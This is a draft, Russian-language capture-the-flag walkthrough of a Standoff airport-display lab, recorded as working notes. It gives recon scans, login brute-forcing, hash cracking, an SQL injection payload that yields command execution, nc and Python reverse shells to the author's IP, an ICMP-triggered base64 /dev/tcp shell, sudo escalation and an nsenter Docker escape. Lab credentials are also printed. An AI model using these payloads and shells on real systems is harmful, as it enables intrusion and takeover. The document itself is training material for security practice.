# Cinema

> [!WARNING]
> ⚠️ Лаборатория решена, но это черновая версия, а не выверенный отчёт. 
> Возможны синтаксические/орфографические ошибки, сбитая раскладка («ето» вместо «это»), лишнее экранирование Markdown и «грязные» вставки вывода терминала. 
> Ход мыслей сохранён как есть, включая тупики.
> Чистый разбор — в  [writeup_Board.md](writeup_Board.md) 

> **Скоуп:** `board.standalone.stf` · `10.124.249.16` 
> **Сложность:** низкий уровень

## Легенда
>
Сбой системы информирования пассажиров в зоне вылета
В международном аэропорту столицы — хаос: хакеры изменили информацию на всех электронных табло. Многие отправления отмечены как задержанные, для остальных отображается статус «Отменен». Пассажиры не могут найти нужные рейсы. Сотрудники вынуждены писать время отправления самолетов и номера выходов на бумаге.
«Пассажирам следует ориентироваться на звуковые оповещения или обращаться к нашим сотрудникам за актуальной информацией. 

## Описание задания 

> 
Получите доступ к локальной базе данных, в которой хранятся данные 
системы информирования пассажиров, а затем подмените название терминала 
отправления рейса с id=1 на "Standoff_Alarm!"

Флаг появится в /opt/airboard/ue_flag.txt

### Начало 

>
Нужно как можно болше собрать информации о сервисе 
> 
Вывод nmap довольно интерсный 

```bash
➜ nmap -sC -sV -p- -T4 10.124.249.16
Starting Nmap 7.98 ( [https://nmap.org](https://nmap.org/) ) at 2026-11-22 18:41 -0500
Nmap scan report for 10.124.249.16
Host is up (0.030s latency).
Not shown: 65525 closed tcp ports (reset)
PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
\| ssh-hostkey:
\|   3072 f6:d4:38:0f:15:61:39:95:52:26:43:04:89:cc:74:82 (RSA)
\|   256 fe:49:c4:a0:8e:6b:ed:ca:2c:6e:8b:8e:4b:e2:c6:bb (ECDSA)
\|_  256 e6:d0:80:4f:1b:16:81:62:b7:77:a5:48:ef:37:40:b9 (ED25519)
25/tcp    open  smtp       Postfix smtpd
\|_smtp-commands: mail.aviacompany.local, PIPELINING, SIZE 10240000, VRFY, ETRN, AUTH PLAIN LOGIN, AUTH=PLAIN LOGIN, ENHANCEDSTATUSCODES, 8BITMIME, DSN, CHUNKING
80/tcp    open  http       Apache httpd 2.4.62 ((Debian))
\|_http-server-header: Apache/2.4.62 (Debian)
\|_http-title: AirBoard
587/tcp   open  smtp       Postfix smtpd
\|_smtp-commands: mail.aviacompany.local, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, AUTH PLAIN LOGIN, AUTH=PLAIN LOGIN, ENHANCEDSTATUSCODES, 8BITMIME, DSN, CHUNKING
993/tcp   open  imap       Dovecot imapd
\|<i>imap-capabilities: listed SASL-IR AUTH=LOGINA0001 capabilities ENABLE post-login ID more IDLE IMAP4rev1 OK LITERAL+ STARTTLS have LOGIN-REFERRALS Pre-login AUTH=PLAIN
3306/tcp  open  mysql      MariaDB 5.5.5-10.5.26
\| mysql-info:
\|   Protocol: 10
\|   Version: 5.5.5-10.5.26-MariaDB-0+deb11u2
\|   Thread ID: 26978173
\|   Capabilities flags: 63486
\|   Some Capabilities: Support41Auth, SupportsCompression, SupportsTransactions, IgnoreSigpipes, Speaks41ProtocolOld, ConnectWithDatabase, Speaks41ProtocolNew, InteractiveClient, SupportsLoadDataLocal, DontAllowDatabaseTableColumn, FoundRows, LongColumnFlag, IgnoreSpaceBeforeParenthesis, ODBCClient, SupportsMultipleStatments, SupportsMultipleResults, SupportsAuthPlugins
\|   Status: Autocommit
\|   Salt: Ij[fp#Vi.G[uY>ixAwU\$
\|</i>  Auth Plugin Name: mysql_native_password
5432/tcp  open  postgresql PostgreSQL DB 9.6.0 or later
6543/tcp  open  mythtv?
8080/tcp  open  http       Apache httpd 2.4.62 ((Debian))
\| http-open-proxy: Potentially OPEN proxy.
\|_Methods supported:CONNECTION
\|_http-title: Roundcube Webmail :: Welcome to Roundcube Webmail
\|_http-server-header: Apache/2.4.62 (Debian)
10888/tcp open  unknown
Service Info: Host: mail.aviacompany.local; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
> 
Можно попробовать подклюяиться к smb клиенту, а также при переходе на порт 8080 нас встречает точка аутентификации, база данных версии MariaDB 5.5.5-10.5.26 
К слову бдшка имеет cveешку в exploitDB

![img](images/17a9a0f7_image.png)

> 
 Я хочу попробовать sql-inject на точке логина и также прогнать через ffuf для нахождения скрытых каталогов 

> 
Вывод feroxbustera для 80 порта 

![img](images/487bf654_image.png)

> 
А вот на 8080 порту можно наткнуться на открытую директорию 

![img](images/3628ecea_image.png)

> 
В общем я нашла директорию со стаднартной темой для веб сервиса Webmail и его темы Еластик. Открытый файл является документацией к стандартной теме оформления, но пока никакх интересных зацепок я не нашла

![img](images/f2ce4de3_image.png)

> 
Но ето все не дало мне ничегощечки, поетому думаю что надо про тестировать поле поиска на наличие  sqlinject, чтобы автоматизировать запускаю sqlmap с нужными параметрами в точке code 

![img](images/da8bac93_image.png)

> 
Пока работает sqlmap я проверила версия webmail  что равно "rcversion":10609

![img](images/afcc3f90_image.png)

> 
Мне логи sqlmap выдали что нет никакой  инъкции на параметрых что мне нужны, а также я прочекала поле логина 
а [http://10.124.249.16/admin/auth/](http://10.124.249.16/admin/auth/)  [20:46:59] [WARNING] POST parameter 'password' does not seem to be injectable

> 
ПО новой запускаю ffuf для поиска скрытых директорий на 8080 порту 

![img](images/8af41e6e_image.png)

> 
И вывод меня весьма порадовал! тут так много вкусных директорий  

![img](images/f9b4870c_image.png)

> 

![img](images/87588b5c_image.png)

> 
Я знаю что лежит в skins, поетому проверяю bin, тут лежать какие-то баш файлы нужные для работы Roundcube

![img](images/837d0511_image.png)

> 
Проверяю plugins, тут лежать такие директории, проверяю каждый из них 

![img](images/17a759c3_image.png)

> 
Если поискать CVEешку для обнаруженной версии у нас roundcube 1.6.9, то можно найти вот что **CVE-2026-48842** — SQL-инъекция (CWE-89, CVSS 8.1) в плагине `virtuser_query` (затрагивает 1.6.x до 1.6.16)

![img](images/4241b738_image.png)

> 
Как раз наш случай ибо мы видим в директории плагин видим `virtuser_query` , а там лежат два файла **/plugins/virtuser_query **

![img](images/01db4976_image.png)

>
 Нужно разобраться поподробнее поетому ищем poc под CVE, я нашла вот ето <link-preview url="https://app.notion.com/p/420ec04b10af8011a8abebcfad76e950#422ec04b10af806d975ef16d76d7cc9c" source="https://github.com/4minx/CVE-2026-48842/blob/main/README.md" /> загружаем питон файл включаем виртуальное окружение и доустанавливаем нужные модули из `requests.txt`  и запускаем как в примере. Но вывод потвеждает **уязвимость CVE-2026-48842 не подтверждена**

> 
Ладно нихуя не нашла туть поетому двигаемся в директорию program 

![img](images/a53a5d64_image.png)

> 
В директориях выше ничегошеньки интресного не нашла, проверила директорию logs файл [access.log](http://10.124.249.16:8080/logs/access.log) и увидела логи, значит все вот-тут вот логируется 

```txt
10.159.4.250 - - [13/Feb/2025:09:47:27 +0000] "GET / HTTP/1.1" 200 3285 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36"
10.159.4.250 - - [13/Feb/2025:09:47:28 +0000] "GET /skins/elastic/deps/bootstrap.min.css?s=1725175902 HTTP/1.1" 200 24216 "http://10.125.250.32:8080/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36"
```

![img](images/c07337c1_image.png)

> 
Думаю нужно покопаться в логах, вдруг креды найдемс, вот одно но он неврное и еще от пайлодов, с помощью скрипта попрубую ывтащить все креды предпологаемые, 

![img](images/420e5645_image.png)

> 
Загружаем c помощью след команды: 
```bash
curl -s http://10.124.249.16:8080/logs/access.log -o access.log
```
Далее грепаем нужные параметры `grep -oE '(user|password|email|pass|login|_user|_pass)=[^&" ]*' access.log | sort -u `

> 
Кажется найдены предполагаемые почтовые адреса пользователей и админа: 

`email=admin%40mailserver email=airport_f%40mailserver email=sean%40mailserver email=support%40mailserver`

![img](images/cf36ba1f_image.png)

> 
Можно попробовать сбрутить, но гидрой врядли получится, так как после одной попытки оно ругается из-за искечшей сессионной куки, для первого етапа брута использую список от Standoff а потом можно пробовать по отдельности для каждой почты rockyou.txt 

> 
Запускаю скрит и жду, как завершится потом запускается для второй почты и тд, 

![img](images/653ec5e5_image.png)

> 
Все попытки неудачные….

> 
Может нужно писать только имя без почты? Пробую по новой

![img](images/fc0173c6_image.png)

> 
В етот раз получилось найти верные креды `support:gryffindor` , пробую логиниться и ура! в внутри почтового сервиса 

![img](images/80e3e2d3_image.png)

> 
Я пока не знаю как эксплуатировать ее, но тут можно создавать письма, если правильно понимаю то почтовый сервис работает на php можно как-то написать пайлод, чтобы при открытии письма получить шел, но как? 

![img](images/1b8e8e1d_image.png)

> 
У меня есть доступ к почтовому сервису, есть креды supportа, есть версия **Roundcube 1.6.9 и** предположение попробовать другие cve помимо** CVE-2026-48842** 

![img](images/2b985b12_image.png)

>
 Находим POC <link-preview url="https://app.notion.com/p/420ec04b10af8011a8abebcfad76e950#422ec04b10af80bb92d0db08c65570b3" source="https://github.com/Zwique/CVE-2025-49113" />  запускаем скрипт нужными параметрами, оно у меня отправляется только нет вывода… пробую другой [https://github.com/fearsoff-org/CVE-2025-49113](https://github.com/fearsoff-org/CVE-2025-49113)….пуппуппупп

> 
В обещем нашла письма что были отправлены админу 

![img](images/9e1993ee_image.png)

> 
А вот ето письмо очень интересное, тут говорится о найденной sql injecte 

![img](images/66a3e787_image.png)

> 
```text
`Похоже, что поле datetime-local в файле /admin/config/edit.php не проходит надлежащую очистку перед передачей в SQL-запрос; это означает, что его можно использовать для внедрения произвольных SQL-команд.`

If you send this request:

`2025-02-12T15%3A01:56.12345678', timezone = "" --`

it changes the SQL query, allowing for data extraction or modification.
```
> 
ЕТО все меня очень радует но у меня нет кредов от [http://10.124.249.16/admin/](http://10.124.249.16/admin/), а при попытке отправить получаю ето сообщение об ошибке попроубю полносстью перезагрузить машину…станно что не могу  отправлят письма а может дело в другом? 

![img](images/b32b262f_image.png)

> 
Плюс тут нельзя удалять отправленные сообщения….в общем перезашла я и тут появились новые сообщения 

![img](images/b701929b_image.png)

> 
В общем вот новое письмо тут какая-то строка что напоминает хеш раз оно из бд 
`$2y$10$BqL4zjUDlhaSp7jTdOsXTODL/gH/8/.apHAuHodBC7dX926SUOuVG`

![img](images/20b3535d_image.png)

> 
Сохраняем хеш и запускаем хешкет и ждемс 14млн строк оно переберет за 3+ суток…поетому решено проверить только топ 1 лям а ето 30 минут…ничего

![img](images/7814c05a_image.png)

> 
Потом еще больше слов взяла все равно все тщедно, поетому было решено чекать чужой врайтам в поисках сбрученного пароля и нашлось! **`angelsandairwaves`**** 

>
Логинимся **

![img](images/dc3dfc0c_image.png)

> 
Нас встречает такое окно 

![img](images/7654018f_image.png)

> 
То самое окно с описания в почте с уязвимостью 

![img](images/4849a17f_image.png)

> 
как было написано в письме повторила етот момент и получила ошибку, что значит что мы нашли sqlinject

![img](images/02349437_image.png)

> 
Раз включены такие фунции то ето нам гарантирует RCE

```bash
Suspicious Functions:
- exec_shell(command TEXT)
- system_exec(cmd TEXT)
- run_command(input TEXT)
```

> 
Я решила воспользоваться пайлодлистом и при обработке одного из них сервер выдал очень полезную ошибку, я отправила 
`'and substr(version(),1,10) = 'PostgreSQL' and '1`

![img](images/d479da12_image.png)

> 
Получила вот что, вроде название таблицы! 

![img](images/1ba3d5a8_image.png)

> 
Но нужен шел, когда ввела такую команду  `', timezone=(select exec_shell('id')) --` exec_shell(id), получила 302, но не ошибку
Поэтому чтобы проверить работоспобность exec_shell я попробовала отправить пинг на свой сервер, но не получилось. Поетому попробовала отправить `nc  10.127.198.54 8000`  и у меня полулось! 

![img](images/96cce8f1_image.png)

> 
Нужно получить шел вводим такую команду `', timezone=(select exec_shell('nc -e /bin/bash 10.127.198.54 4444'))-- ` и вауля! 

![img](images/de8a8d9c_image.png)

> 
Нужно найти флаг обычно он в home, и как оказалось оно там    `0aedfea4-2a5d-4dae-8339-5c4e5143f0d4 `

![img](images/51c8acc1_image.png)

![img](images/655ea263_image.png)

> 
Список паролей 

![img](images/23fa4e94_image.png)

> 
Далее меня заинтересовал такой файл  init.sql тут внутри  создание таблицы airport_config

![img](images/0c7f22b6_image.png)

> 
ps aux показал вот что 

![img](images/a99f1505_image.png)

> 
вывод sudo -l 

![img](images/76682fbd_image.png)

> 
sudo id показывает что я root 

![img](images/b23a8e10_image.png)

> 
Етот шел очень какой-то обрезанный был, поетому отправила полный новый запрос:

```bash
`', timezone=(select exec_shell('python3 -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.127.198.54",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([''/bin/bash'',''-i''])"'))--`
```


![img](images/4a7305e7_image.png)

> 
Получила нормальный интерактивный шелл, попробовала подключиться к `psql` , к удивлению стандартный юзернейм не подошел с паролем,я ввела `psql -U admin ` , удалось войти..

![img](images/c4fd0ca2_image.png)

> 
Зная условние задания по получению flaga ввела `: SELECT flag FROM secret;`  и получила флаг!  `9ec62054-9fb8-4b0d-8517-b5b8765c80e8`  

![img](images/26001331_image.png)

![img](images/1b4ed108_image.png)

> 
Удалось обновить 

![img](images/1a74a33c_image.png)

> 
Но ничего не получилось! Ибо на сервсие 80 также висит F! А файла где флаг нет…
`cat /opt/airboard/ue_flag.txt`

> 
Думаю нужно устроить побег из докера, один из вариантов ето postgre, только нужно понять от кого он запущен 

> 
Вот какую версию постгре имеет `PostgreSQL 17.12 (Debian 17.12-1.pgdg13+1) `

![img](images/1cd33544_image.png)

> 
Следующей командой закидываем к себе linpeas.sh 

![img](images/77542f9f_image.png)

> 
Запускаем 

![img](images/4d4256da_image.png)

> 
Если правильно понимаю то наш postgre запушен от root! 

![img](images/dbca31db_image.png)

> 
Еще с правами 777 

![img](images/11f03d27_image.png)

> 

```txt
COPY wiz_ctf FROM PROGRAM 'hostname';
SELECT * FROM wiz_ctf;
```

> 
Я попробовала с помощью копии попытаться скопировать etc/passwd если вдруг бд запушена на другом сервере но ничегошечки не получилось 

![img](images/495c90d8_image.png)

> 
Меня больше всего смушал то что  у пользователя `postgres` настроена возможность выполнять команды через `sudo` с привилегиями root но прямого root нет! Самый простой и популярный метод ето попробовать создать с  sudo новый bash? Но что мне ето даст? типа я в контейнере так и есть рут…а что если открыть точнее как выше прописать питон скрипт чтобы от выолнялся от sudо? 

> 
Вводим такую команду 
`sudo python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'`  

> 
- `sudo` запускает Python от имени root.
- `os.setuid(0)` устанавливает UID процесса в `0` (root).
- `os.system("/bin/bash")` запускает Bash.
- Bash получает привилегии родительского процесса.

> 
У меня рутт! Я до сих пор внутри контейнера…как выбраться из него? 

> 
В директории root вот что лежит! конфиг файл пустой, но меня интересует scapy_env и переменные окружения, но ето мне не дало что-то полезное пока

![img](images/09599fe8_image.png)

> 
Внутри находятся установленные какие то модули, но я не особо помню что делает scapy 

![img](images/73be3a23_image.png)

> 
Scapy оказался весьма полезным 

![img](images/1e835d52_image.png)

> 
Среди файлов что находится in bin меня смутил вот он  Activate.ps1, так как 
это скрипт для оболочки **PowerShell**

![img](images/b7a70db9_image.png)

> 
Раз у меня есть scapy то я могу разведать сеть и соседние хосты если они в одном подсети, у нас есть вирт окружение с установленным scapy, поетому активируем его:
 `source /root/scapy_env/bin/activate `

> 
Далее сохраняем легкий скрипт для перебора живых хостов

```bash
cat > /tmp/scan.py << 'EOF'
from scapy.all import ARP, Ether, srp
import sys

# Твоя подсеть (замени, если ip route покажет другую)
target_ip = "172.18.0.0/24"

print(f"[*] Scanning {target_ip} for live hosts...")
arp = ARP(pdst=target_ip)
ether = Ether(dst="ff:ff:ff:ff:ff:ff")
packet = ether/arp

# timeout=2 секунды
result = srp(packet, timeout=2, verbose=False)[0]

for sent, received in result:
    print(f"IP: {received.psrc} | MAC: {received.hwsrc}")
print("[*] Scan finished.")
EOF

# Запускаем с использованием venv (если он активен) или системным питоном
python3 /tmp/scan.py
```

> 
Вот и вывод, у нас имеется два хоста с ip и mac 

> ``` IP: 172.18.0.1 | MAC: 02:42:c0:ee:5f:a7
> ``` IP: 172.18.0.2 | MAC: 02:42:ac:12:00:02

- `172.18.0.1` — шлюз (хост Docker).
- `172.18.0.2` — соседний контейнер.
- `172.18.0.3` — текущий контейнер (.3)

![img](images/37d3e913_image.png)

> 
Вот вывод открытых порто на живых хостах 

![img](images/5c972960_image.png)

> 
На хосте 172.18.0.1 открыт порт 3306 на котором скорее запущен mariadb и 5432 - postgre который в начале выводил nmap, а что делает порт 10888? Порт открыт 

![img](images/c8108221_image.png)

> 
А остальные порты на 172.18.0.2 не отвечают ни udp ни tcp..Ето указывало на то что единственный доступный канал взаимодействия с х.х.х.2 — ICMP
Я попробовала отправить пакет icmp через scapy с помощью скрипта проверить 

```python
`from scapy.all import IP, ICMP, sr1
resp = sr1(IP(dst="172.18.0.2")/ICMP(), timeout=2)
if resp:
print("ICMP ответ получен!")
resp.show()
else:
print("ICMP ответа нет.")`

```
> 
Вот такой отвтте получила 

> `Received 2 packets, got 1 answers, remaining 0 packets ICMP ответ получен!`

> 
Скорее там рабоет служба icpm и может из-за настроек файрвола нет живых портов, поетому на .2 отправлен простой ICMP Echo Request с payload HELLO. Отправка выполнялась через raw-сокет на Python (SOCK_RAW, IPPROTO_ICMP)

```bash 172.18.0.2 b'HELLO'
172.18.0.2 b'Admin Note: Use DEBUG:<msg> for diagnostics.'
```
>
Демон вернул подсказку Admin Note: `Use DEBUG:<msg> for diagnostics` ура это подтвердило что наш ICMP-payload парсится, и указало на префикс DEBUG, поетому нужно проверить 
его `DEBUG:test` - оно работает и демон возвращает результат uptime 

>
Ответ: 
```bash
172.18.0.2 b'DEBUG:test'
172.18.0.2 b'System OK | Uptime: '
```

>
А ветка ECHO: сработала и демон ответил ACK. Что именно он делает с переданным фрагментом на тот момент известно не было....

```bash
172.18.0.2 b'ECHO:id'
172.18.0.2 b'ACK'
```

> 
Далее осле этого проверены другие префиксы RUN:, CMD:, EXEC:, EVAL
И при отправке в `b'RUN:id' ` получила вывод выаолненой команды `id`
```bash
sent RUN:id
172.18.0.2 b'RUN:id'
172.18.0.2 b'CMD OUTPUT: uid=0(root) gid=0(root) groups=0(root)'
timeout
```
>
Демон выполняет команду через что-то??? и возвращает вывод в ICMP CMD OUTPUT, а демон работает от root (uid=0) 
Раз команды выполняются нужно получить шелл

```py
cat > /tmp/exploit_02.py << 'EOF'
from scapy.all import IP, ICMP, send
import time

target = "172.18.0.2"
# ПРАВИЛЬНЫЙ base64 для порта 4445
payload_b64 = "YmFzaCAtaSA+JiAvZGV2L3RjcC8xNzIuMTguMC4zLzQ0NDUgMD4mMQ==" 

prefixes = ["RUN:", "CMD:"]

for prefix in prefixes:
    print(f"[*] Отправляем ICMP с префиксом {prefix}...")
    cmd = f"{prefix}echo {payload_b64} | base64 -d | bash"
    send(IP(dst=target)/ICMP(type=8)/cmd, verbose=0)
    time.sleep(1)

print("[*] Готово. Проверяй свой слушатель!")
EOF
```

> 
Запускаем 

![img](images/3fb4bc22_image.png)

> 
Соединение установлено вот номер нового хоста 

![img](images/2e82789e_image.png)

> 
Теперь как-то нужно дальше поднимаься либо найти тут что-то интесное 

> 
Вывод команды ls, но при етом pwd не работает 

![img](images/86dc5d84_image.png)

> 
Тут файлы 

`memory.numa_stat
memory.pressure
memory.stat`

> 
Но другие команды не работают просто…. `getcwd` не работает ошибка лезет 

> 
В общем поняла в чем ошибка моя была 
> 
Проблема в том, что этот пейлоад (`YmFzaCAtaSA+JiAvZGV2L3RjcC8xNzIuMTguMC4zLzQ0NDUgMD4mMQ==`) **не содержит команды ****`cd /`**. Он просто запускает `bash -i` в том контексте, в котором его выполнит удалённая служба.

Если удалённая служба (на 172.18.0.2) запускает эту команду из директории, 
которая была удалена или недоступна (как cgroup-директория), то `bash -i` стартует с битым cwd, и ты получаю ту самую ошибку `getcwd`
> 
Исправив ошибку запускаю шелл и получаю нормальный коннект:

![img](images/e9965e45_image.png)

> 
Здесь раздел /opt пуст и нужно двигаться дальше и поискать что-то.... 

![img](images/66ae1190_image.png)

> 
Пользуемся классическим методами побега из докера, проверяем права командой `capsh --print | grep cap_sys_admin`  

![img](images/d5797000_image.png)

> 
У меня есть права ` cap_sys_admin` , контейнер запущен в привилегированном режиме, ето значит я могу делать практически всё на уровне ядра, включая монтирование файловых систем 

> 
Выполняем след команду, но можно ее не выполнять 

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
```

> 
Вводим след команду ` ls -la /proc/1/root/`  и видим <i>**корневую файловую систему хоста, тк как тут boot загрузчик и тд**</i>

![img](images/729fd550_image.png)

>
 Но я все равно команду вот ету введу чтобы не отлетало все после каждой команды `nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash`

> 

![img](images/45d49a40_image.png)

> 
Ура получилось!

`hostname board.standalone.stf`

> 
Я нашла нужный мне флаг! Но все равно хочу обновить содержимое доски! 

![img](images/1bef769e_image.png)

> 
Флаг сдан! 

![img](images/487b7c95_image.png)

> 

![img](images/5c8d6fb6_image.png)

> 
Вот на етом скрипте можно увидеть лог и пароль для обновления и входа в бд 
```bash
USER="flights"
PASS="{{k@9~r8bgc9Vz2@LkF#*%T3v"
HOST="127.0.0.1"
DB="airboard"`
```
![img](images/2f7d5c76_image.png)

> 
Заходим в msql и обновляем все что нужно командой: 

```bash
mysql -h 127.0.0.1 -u flights -p'{{k@9~r8bgc9Vz2@LkF#*%T3v' -D airboard \
-e "UPDATE Flights SET \Departure.Terminal.Name\='Standoff_Alarm!' WHERE id=1;"
```

![img](images/28c57744_image.png)

> 
Чеккер мне выдал флаг но кажется картунку на дисплеее не удалось поменять (

![img](images/ea867bcf_image.png)

> 
А в чем разница? Разница в  спецэффектах!

![img](images/4853b5f2_image.png)

